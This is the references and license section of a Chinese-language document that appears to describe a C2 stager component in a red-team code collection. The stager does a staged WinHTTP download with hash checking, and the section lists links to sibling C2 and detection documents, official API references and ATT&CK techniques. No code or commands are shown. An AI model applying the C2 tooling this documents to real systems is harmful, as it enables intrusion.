- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层配置注入、JSON Lines 字段、退出码 0–4 与短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-69 需求行与完成标准（本次按限制只写目标卡文件，未修改清单与 README）。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 `transport/` 分类。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[网络检测与协议日志检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)：Stager 分阶段下载观测、Sysmon 字段与审计隔离衔接，仅作相对链接，未复制其正文。
- [mTLS 双向证书 C2 通道](mTLS双向证书通道.md)：同目录 WinHTTP 会话生命周期、`Cert:\CurrentUser\Root` 测试 CA 信任准备与 D02 日志/构建写法参考。
- [HTTP 轮询 WinHTTP](../beacon/HTTP轮询WinHTTP.md)：同目录 WinHTTP 同步 API 与超时选项写法参考。

### 官方文档与标准（取得日期 2026-12-23）

| 来源 | URL | 版本 / 核对内容 |
| --- | --- | --- |
| Microsoft Learn：WinHttpOpen | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopen> | 会话句柄与 `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` |
| Microsoft Learn：WinHttpConnect / WinHttpOpenRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpconnect> ；<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest> | `WinHttpConnect` 主机与端口、`GET` 与 `WINHTTP_FLAG_SECURE` |
| Microsoft Learn：WinHttpSetOption / WinHTTP Option Flags | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsetoption> ；<https://learn.microsoft.com/en-us/windows/win32/winhttp/option-flags> | `WINHTTP_OPTION_CONNECT_TIMEOUT`、`SEND_TIMEOUT`、`RECEIVE_TIMEOUT` |
| Microsoft Learn：WinHttpSendRequest / WinHttpReceiveResponse / WinHttpQueryHeaders / WinHttpReadData | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsendrequest> ；<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreceiveresponse> ；<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders> ；<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpreaddata> | 握手触发时机、`WINHTTP_QUERY_STATUS_CODE`/`CONTENT_LENGTH` 与 `WINHTTP_QUERY_FLAG_NUMBER`、分块读取与 `got==0` 结束条件 |
| Microsoft Learn：WinHTTP Error Messages | <https://learn.microsoft.com/en-us/windows/win32/winhttp/error-messages> | `ERROR_WINHTTP_TIMEOUT`(12002)、`ERROR_WINHTTP_SECURE_FAILURE`(12175)、`ERROR_WINHTTP_HEADER_NOT_FOUND` |
| Microsoft Learn：BCryptOpenAlgorithmProvider / BCryptCreateHash / BCryptHashData / BCryptFinishHash | <https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcryptopenalgorithmprovider> ；<https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcryptcreatehash> ；<https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcrypthashdata> ；<https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcryptfinishhash> | `BCRYPT_SHA256_ALGORITHM`、滚动哈希与 `BCryptDestroyHash`/`BCryptCloseAlgorithmProvider` 释放顺序 |
| Microsoft Learn：Sysmon 事件 | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | 事件 ID 1（ProcessCreate）、3（NetworkConnect，默认禁用）、11（FileCreate）、22（DnsQuery） |
| RFC 9110（HTTP Semantics） | <https://www.rfc-editor.org/rfc/rfc9110> | 200、401/403、404、413 状态码与 `Content-Length` 语义 |
| RFC 8259（JSON） | <https://www.rfc-editor.org/rfc/rfc8259> | 配置文件语法、BOM 与转义约束 |
| MITRE ATT&CK：T1105；T1071.001 | <https://attack.mitre.org/techniques/T1105/> ；<https://attack.mitre.org/techniques/T1071.001/> | Ingress Tool Transfer；Application Layer Protocol: Web Protocols（2026-12-23 核对） |

### 许可

本文与所附 C++17 源码为项目补写原创内容，采用 MIT 许可，取得日期 2026-12-23。Windows SDK、WinHTTP、CNG/BCrypt、Sysmon 文档归 Microsoft 所有，RFC 归 IETF，MITRE ATT&CK 编号与名称归 The MITRE Corporation，仅作出处标注，未复制其文档或源码。示例中的 `127.0.0.1`、`8443`、`/api/v1/stage2`、全零 `<EXPECTED_SHA256>`、时间戳与日志摘要前缀均为隔离靶场虚构或占位值；文中不含真实域名、公网 IP、真实证书、私钥、令牌、凭据与真实恶意代码。
